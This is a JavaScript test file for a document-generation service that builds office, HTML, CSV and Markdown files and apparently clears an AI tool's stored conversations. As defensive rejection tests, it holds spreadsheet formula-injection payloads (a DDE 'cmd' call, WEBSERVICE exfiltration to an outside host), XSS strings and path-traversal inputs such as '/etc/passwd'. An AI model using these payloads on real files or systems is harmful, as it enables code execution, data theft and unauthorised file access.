'use strict';

// Builds real files with make-file.py. Needs Python with python-docx, openpyxl and python-pptx.

const test = require('node:test');
const assert = require('node:assert/strict');
const { execFileSync } = require('node:child_process');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { DatabaseSync } = require('node:sqlite');
const { createDocuments, clearAgyHistory } = require('./documents.js');

const python = process.env.DOC_PYTHON || (process.platform === 'win32' ? 'python' : 'python3');
const script = path.join(__dirname, '../make-file.py');
function setup(t) {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'docs-test-'));
  for (const d of ['research', 'uploads', 'inbox', 'uni']) fs.mkdirSync(path.join(root, d));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  return { root, docs: createDocuments({ db: new DatabaseSync(':memory:'), root, script, python }) };
}
const py = (code, file) => execFileSync(python, ['-c', code, file], { encoding: 'utf8', env: { ...process.env, PYTHONIOENCODING: 'utf-8' } }).trim();
const doc = { title: 'Lab report', subtitle: 'OS', blocks: [{ h: 'Aim' }, { p: 'Measure **speed** and see [the notes](https://example.com/a?b=1&c=2).\n\nSecond <b>paragraph</b>' }, { list: ['one', 'two'], numbered: true }, { h2: 'Again' }, { list: ['uno'], numbered: true }, { list: ['x'] }, { table: [['Run', 'Time'], ['1', 20], ['2']] }] };

test('Word: headings, lists that restart, tables and links open correctly', async (t) => {
  const { docs, root } = setup(t);
  const made = await docs.make({ name: 'Lab report.docx', kind: 'docx', content: doc, taskId: 7 });
  assert.equal(made.rel, 'research/task7-Lab-report.docx');
  const out = JSON.parse(py(`import sys,json,docx
d=docx.Document(sys.argv[1])
print(json.dumps({"s":[[p.style.name,p.text] for p in d.paragraphs],"t":[[c.text for c in r.cells] for r in d.tables[0].rows],"n":[p._p.pPr.numPr.numId.val for p in d.paragraphs if p.style.name=="List Number"],"l":[r.target_ref for r in d.part.rels.values() if r.is_external]}))`, made.path));
  assert.deepEqual(out.s.slice(0, 5), [['Title', 'Lab report'], ['Subtitle', 'OS'], ['Heading 1', 'Aim'], ['Normal', 'Measure speed and see the notes.'], ['Normal', 'Second <b>paragraph</b>']]);
  assert.deepEqual(out.t, [['Run', 'Time'], ['1', '20'], ['2', '']]);
  assert.equal(out.n[0], out.n[1]);
  assert.notEqual(out.n[1], out.n[2]);
  assert.deepEqual(out.l, ['https://example.com/a?b=1&c=2']);
  assert.deepEqual(fs.readdirSync(path.join(root, 'research')), ['task7-Lab-report.docx']); // nothing half-made left behind
});

test('Excel: numbers, dates and sums work, and formulas that reach outside are refused', async (t) => {
  const { docs, root } = setup(t);
  const made = await docs.make({ name: 'b', kind: 'xlsx', content: { sheets: [{ name: 'Costs/2026', rows: [['Item', 'Amount', 'On'], ['Books', 1200, '2026-12-23'], ['Total', '=SUM(B2:B2)', ''], ['Phone', '0300', '']] }] } });
  assert.deepEqual(JSON.parse(py(`import sys,json,openpyxl
w=openpyxl.load_workbook(sys.argv[1]);s=w.active
print(json.dumps([s.title,s.freeze_panes,[[str(c.value) for c in r] for r in s.iter_rows()],s["B2"].data_type,s["B3"].data_type,s["B4"].data_type]))`, made.path)),
  ['Costs 2026', 'A2', [['Item', 'Amount', 'On'], ['Books', '1200', '2026-12-23 00:00:00'], ['Total', '=SUM(B2:B2)', 'None'], ['Phone', '0300', 'None']], 'n', 'f', 's']);
  for (const bad of ['=WEBSERVICE("https://x.example/"&A1)', '=HYPERLINK("https://x.example","ok")', "=cmd|' /C calc'!A0", '=[other.xlsx]Sheet1!A1', "='C:\\[x.xlsx]S'!A1", '=IMPORTXML("a","b")', '=SUM(INDIRECT("A1"))', '=_xlfn.WEBSERVICE(A1)']) {
    await assert.rejects(docs.make({ name: 'x', kind: 'xlsx', content: { sheets: [{ rows: [[bad]] }] } }), /allowed/, bad);
  }
  await docs.make({ name: 'ok', kind: 'xlsx', content: { sheets: [{ name: 'A', rows: [[1]] }, { name: 'My sheet', rows: [["=IF(A!A1>0,\"see https://a.example\",'My sheet'!B1)"]] }] } });
  assert.equal(fs.readdirSync(path.join(root, 'research')).length, 2);
});

test('PowerPoint: slides, points, tables and notes', async (t) => {
  const { docs } = setup(t);
  const made = await docs.make({ name: 'demo', kind: 'pptx', content: { title: 'Demo', slides: [{ title: 'Why', points: ['Fast', '**Safe**'], notes: 'Say hi' }, { title: 'Numbers', table: [['A', 'B'], [1, 2]] }] } });
  assert.deepEqual(JSON.parse(py(`import sys,json,pptx
d=pptx.Presentation(sys.argv[1])
print(json.dumps([[s.shapes.title.text for s in d.slides],[p.text for p in d.slides[1].placeholders[1].text_frame.paragraphs],d.slides[1].notes_slide.notes_text_frame.text,[s.has_table for s in d.slides[2].shapes].count(True)]))`, made.path)), [['Demo', 'Why', 'Numbers'], ['Fast', 'Safe'], 'Say hi', 1]);
  await assert.rejects(docs.make({ name: 'x', kind: 'pptx', content: { slides: [{ title: 'a', points: Array(10).fill('p') }] } }), /At most 9/);
});

test('web pages carry no scripts or outside content, and CSV cells are not formulas', async (t) => {
  const { docs } = setup(t);
  const page = await docs.make({ name: 'p', kind: 'html', content: { title: '<script>alert(1)</script>', blocks: [{ p: '<img src=x onerror=alert(1)> [a](https://ok.example/"onclick="x) [b](javascript:alert(1))' }] } });
  const html = fs.readFileSync(page.path, 'utf8');
  assert.ok(!/<script|<img|<a[^>]*(?:onclick="|javascript:)/i.test(html), html.slice(-600));
  assert.match(html, /default-src 'none'/);
  const sheet = await docs.make({ name: 'c', kind: 'csv', content: { rows: [['=1+1', '-5', '+92 300', 3, '@x', 'a,b']] } });
  assert.equal(fs.readFileSync(sheet.path, 'utf8').trim(), '\ufeff\'=1+1,-5,\'+92 300,3,\'@x,"a,b"'.trim());
});

test('a change keeps the version before, undo brings it back, and a failed change alters nothing', async (t) => {
  const { docs, root } = setup(t);
  const made = await docs.make({ name: 'r', kind: 'docx', content: doc, taskId: 1 });
  const words = () => py('import sys,docx;print(" ".join(p.text for p in docx.Document(sys.argv[1]).paragraphs))', made.path);
  await docs.edit(made.rel, { changes: [{ find: 'Lab report', replace: 'Final report' }, { find: '20', replace: '25' }] }, 2);
  assert.match(words(), /^Final report/);
  assert.equal(docs.content(made.rel).content.blocks[6].table[1][1], 25); // still a number
  const bytes = fs.readFileSync(made.path);
  await assert.rejects(docs.edit(made.rel, { changes: [{ find: 'not there', replace: 'x' }] }), /not in the file/);
  await assert.rejects(docs.edit(made.rel, { content: { blocks: [{ nope: 1 }] } }), /Unknown block/);
  assert.deepEqual(fs.readFileSync(made.path), bytes);
  assert.equal(docs.list()[0].versions, 1);
  assert.deepEqual(await docs.undo(made.rel), { left: 0 });
  assert.match(words(), /^Lab report/);
  await assert.rejects(docs.undo(made.rel), { statusCode: 409 });
  assert.match(docs.preview(made.rel).markdown, /^# Lab report\n\nOS\n\n## Aim[\s\S]*1\. one\n2\. two[\s\S]*\| Run \| Time \|\n\| --- \| --- \|\n\| 1 \| 20 \|/);
  assert.deepEqual(fs.readdirSync(path.join(root, 'research')), ['task1-r.docx']);
});

test('clearing removes files and versions, and leaves the folders and anything outside them', async (t) => {
  const { docs, root } = setup(t);
  await docs.make({ name: 'n', kind: 'md', content: { text: 'a' } });
  await docs.edit('research/n.md', { content: 'b' });
  fs.writeFileSync(path.join(root, 'uploads/a.pdf'), 'x');
  fs.writeFileSync(path.join(root, 'keep.txt'), 'x');
  assert.equal(await docs.clear(), 2);
  assert.deepEqual(docs.list(), []);
  assert.deepEqual(fs.readdirSync(root).sort(), ['inbox', 'keep.txt', 'research', 'uni', 'uploads']);
});

test("the AI tool's stored conversations are deleted, but not its login or settings", (t) => {
  const { root } = setup(t);
  for (const f of ['conversations/a.db', 'brain/x/deep/step.txt', 'log/cli.log', 'builtin/skills/s.md', 'cache/last_conversations.json', 'cache/onboarding.json', 'conversation_summaries.db', 'installation_id', 'oauth_token']) {
    fs.mkdirSync(path.dirname(path.join(root, 'agy', f)), { recursive: true });
    fs.writeFileSync(path.join(root, 'agy', f), 'x');
  }
  assert.equal(clearAgyHistory(path.join(root, 'agy')), 3);
  assert.deepEqual(fs.readdirSync(path.join(root, 'agy'), { recursive: true, withFileTypes: true }).filter((e) => e.isFile()).map((e) => e.name).sort(), ['installation_id', 'oauth_token', 'onboarding.json', 's.md']);
  assert.equal(clearAgyHistory(path.join(root, 'nowhere')), 0);
});

test('old notes can be changed, uploads can only be pinned, and nothing outside is reachable', async (t) => {
  const { docs, root } = setup(t);
  fs.writeFileSync(path.join(root, 'research/task3-plan.md'), 'Monday: rest');
  await docs.edit('research/task3-plan.md', { changes: [{ find: 'rest', replace: 'work' }] });
  assert.equal(fs.readFileSync(path.join(root, 'research/task3-plan.md'), 'utf8'), 'Monday: work');
  fs.writeFileSync(path.join(root, 'uploads/a.docx'), 'x');
  await assert.rejects(docs.edit('uploads/a.docx', { content: {} }), /not made here/);
  docs.pin('uploads/a.docx', true);
  assert.equal(docs.list().find((f) => f.path === 'uploads/a.docx').pinned, true);
  assert.equal(docs.content('uploads/a.docx'), null);
  fs.writeFileSync(path.join(root, 'secret.md'), 'no');
  for (const bad of ['../secret.md', 'secret.md', 'research/../secret.md', 'research/..\\secret.md', 'research/.x.md', '/etc/passwd', '', null]) {
    await assert.rejects(docs.edit(bad, { content: 'x' }), /not found/, String(bad));
    assert.throws(() => docs.pin(bad, true), /not found/);
  }
  const twice = [await docs.make({ name: 'n', kind: 'md', content: { text: 'a' } }), await docs.make({ name: 'n', kind: 'md', content: { text: 'b' } })];
  assert.deepEqual(twice.map((f) => f.rel), ['research/n.md', 'research/n-2.md']);
});
